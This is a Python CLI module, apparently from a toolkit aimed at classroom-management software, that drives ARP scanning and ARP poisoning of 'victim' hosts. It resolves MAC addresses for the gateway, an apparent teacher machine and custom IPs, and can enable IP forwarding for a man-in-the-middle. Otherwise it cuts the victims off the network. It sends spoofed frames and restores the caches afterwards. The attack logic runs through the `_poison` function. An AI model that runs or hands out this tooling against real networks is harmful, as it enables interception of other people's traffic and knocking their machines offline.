# -*- coding: utf-8 -*-
"""CLI：arp 子命令（env / scan / poison / restore / lab）。

为什么要有它：界面上能做的事，脚本里也得能做 —— 机房批量验证、CI 里跑一次「能不能发二层帧」，
总不能开个窗口点按钮。参数解析在 parser.py，这里只做执行与打印（与 GUI 共用 domain/arp_plan）。

设计上刻意**没有默认的示例 IP**：以前默认 --victim 10.13.0.57 会在用户的机器上对不存在的地址
发帧，报错信息还指向「对方没响应」，纯属误导。现在缺参数就直接说缺什么。
"""
from __future__ import annotations

import sys

from oseasy_toolkit.domain import arp_plan as PLAN
from oseasy_toolkit.features.discovery import arp as ARP


def _split_list(text):
    """把逗号/分号/空格分隔的目标拆开（保持顺序、去重）。"""
    out = []
    for chunk in (text or "").replace(";", ",").replace(" ", ",").split(","):
        item = chunk.strip()
        if item and item not in out:
            out.append(item)
    return out


def _iface(name):
    """取网卡；取不到就打印原因并返回 None。"""
    row = ARP.find_iface(name)
    if row is None:
        print("没有可用网卡" + ("（%s）" % name if name else ""))
        return None
    if not row.get("mac"):
        print("网卡 %s 读不到 MAC" % row["name"])
        return None
    return row


def _victims(text, iface_name, need_mac=True):
    """把 IP 列表补成 {ip, mac}；查不到就主动解析一次（不再要求用户先 ping）。"""
    rows = []
    for ip in _split_list(text):
        mac = ARP.mac_of(ip, iface_name) or ARP.resolve_mac(ip, iface_name)
        if not mac and need_mac:
            print("跳过 %s：解析不到它的 MAC（目标可能关机/不同网段，或被交换机 ARP 抑制；"
                  "确认后可加 --*-mac 手填）" % ip)
            continue
        rows.append({"ip": ip, "mac": mac})
    return rows


def _context(args, iface, victims):
    """把命令行的输入拼成 domain 需要的上下文（缺谁就留空，由 domain 报错）。"""
    gateway_ip = args.gateway or iface.get("gateway", "")
    teacher_ip = args.teacher or ""
    custom_ip = args.spoof or ""
    return {
        "my_mac": iface.get("mac", ""),
        "my_ip": iface.get("ip", ""),
        # 本机全部地址：只比 my_ip 会漏掉其余网卡的地址，那些地址被当成受害机时
        # 会把自己的网关条目改掉（1.28.4 真机 bug：目标断网，本机也断网）
        "local_ips": [one.get("ip") for one in ARP.ifaces() if one.get("ip")],
        "prefix": iface.get("prefix") or 24,
        "gateway_ip": gateway_ip,
        # 手填优先；没填就主动解析（邻居表 → ARP 请求 → ping 兜底），不把这一步留给用户
        "gateway_mac": args.gateway_mac
        or ARP.resolve_mac(gateway_ip, iface.get("name")),
        "teacher_ip": teacher_ip,
        "teacher_mac": args.teacher_mac
        or ARP.resolve_mac(teacher_ip, iface.get("name")),
        "custom_ip": custom_ip,
        "custom_mac": args.spoof_mac
        or ARP.resolve_mac(custom_ip, iface.get("name")),
        "victims": victims,
        "forward_ok": ARP.forward_supported()[0],
    }


def _env(_args):
    diag = ARP.diag()
    print("后端：%s（%s）" % (diag["backend"]["kind"], diag["backend"]["note"]))
    row = diag.get("iface") or {}
    if row:
        print("默认网卡：%s  MAC %s  IP %s/%s  网关 %s" % (
            row["name"], row["mac"], row["ip"] or "-", row["prefix"] or "-",
            row["gateway"] or "无"))
    print("邻居表：%d 条" % diag["neighbors"])
    print("内核转发：%s（%s）" % (diag["forward"]["value"], diag["forward"]["note"]))
    if diag["notes"]:
        print("注意：")
        for note in diag["notes"]:
            print("  · " + note)
    print("无效条件：")
    for one in diag["limits"]:
        print("  · " + one)
    return 0 if diag["backend"]["ok"] else 1


def _scan(args):
    row = _iface(args.iface)
    if row is None:
        return 2
    cidr = args.cidr or ARP.subnet_of(row["name"])
    if not cidr:
        print("网卡 %s 没有 IPv4 地址，无法确定网段；用 --cidr 指定" % row["name"])
        return 2
    scope = ARP.scan_scope(cidr, row["ip"])
    if scope != cidr:
        print("网段 %s 太大，收到 %s 扫（同一广播域够用）" % (cidr, scope))
    print("扫描 %s（%s）…" % (scope, row["name"]))
    try:
        rows = ARP.scan_cidr(scope, row["name"], timeout=args.timeout)
    except Exception as exc:
        print("扫描失败：%s" % exc)
        return 2
    for item in rows:
        print("%-16s %s" % (item["ip"], item["mac"]))
    print("共 %d 台在线" % len(rows), file=sys.stderr)
    return 0 if rows else 1


def _poison(args):
    row = _iface(args.iface)
    if row is None:
        return 2
    victims = _victims(args.victim, row["name"])
    if not victims:
        print("没有可用受害机：先用 `arp scan --cidr <网段>` 找到它们的 MAC")
        return 2
    plan = PLAN.build(args.scene, _context(args, row, victims))
    if not plan["ok"]:
        print("不能开始：" + "；".join(plan["problems"]))
        return 2
    print(plan["summary"])
    for step in plan["steps"]:
        print("  · " + step)
    for warning in plan["warnings"]:
        print("  注意：" + warning)
    if args.dry_run:
        for victim_ip, spoof_ip, hexed in ARP.dry_run(plan["dirs"], row["mac"]):
            print("%s <- %s : %s" % (victim_ip, spoof_ip, hexed))
        return 0
    if not args.yes:
        try:
            answer = input("继续？[y/N] ")
        except EOFError:
            print("非交互环境：加 --yes 表示已确认")
            return 2
        if answer.strip().lower() not in ("y", "yes"):
            return 1
    if plan["forward"]:
        ok, note = ARP.forward_set(True)
        print(note)
        if not ok:
            print("转发开不了，中间人会退化成断网")
    sent = 0
    try:
        sent = ARP.poison(plan["dirs"], row["device"], row["mac"],
                          interval=args.interval, count=args.count)
    except KeyboardInterrupt:
        print("\n已中断")
    finally:
        if not args.no_restore:
            done, skipped = ARP.restore(plan["dirs"], row["device"])
            print("已恢复 %d 个方向%s" % (done, ("；%d 个方向缺真实 MAC" % len(skipped))
                                        if skipped else ""))
        if plan["forward"]:
            ARP.forward_set(False)
    print("共发送 %d 帧" % sent)
    return 0


def _restore(args):
    row = _iface(args.iface)
    if row is None:
        return 2
    spoof = args.spoof or ""
    if not spoof:
        print("需要 --spoof 指定要撤掉的那个 IP")
        return 2
    real_mac = args.spoof_mac or ARP.mac_of(spoof, row["name"])
    if not real_mac:
        print("%s 的真实 MAC 未知：用 --spoof-mac 指定，否则只能等对方缓存过期" % spoof)
        return 2
    dirs = []
    for victim in _victims(args.victim, row["name"]):
        dirs.append({"victim_ip": victim["ip"], "victim_mac": victim["mac"],
                     "spoof_ip": spoof, "real_mac": real_mac,
                     "role": PLAN.ROLE_FORWARD})
    if not dirs:
        return 2
    done, skipped = ARP.restore(dirs, row["device"], repeat=args.repeat)
    print("已恢复 %d 个方向" % done)
    return 0 if done else 1


def _lab(args):
    return ARP.run_lab(out_path=args.out, keep=args.keep)


def cmd_arp(args):
    """arp 子命令入口：按 action 分发。"""
    action = getattr(args, "action", "") or ""
    handler = {"env": _env, "scan": _scan, "poison": _poison,
               "restore": _restore, "lab": _lab}.get(action)
    if handler is None:
        print("未知动作：%s（可用：env / scan / poison / restore / lab）" % action)
        return 2
    return handler(args)


__all__ = ["cmd_arp"]
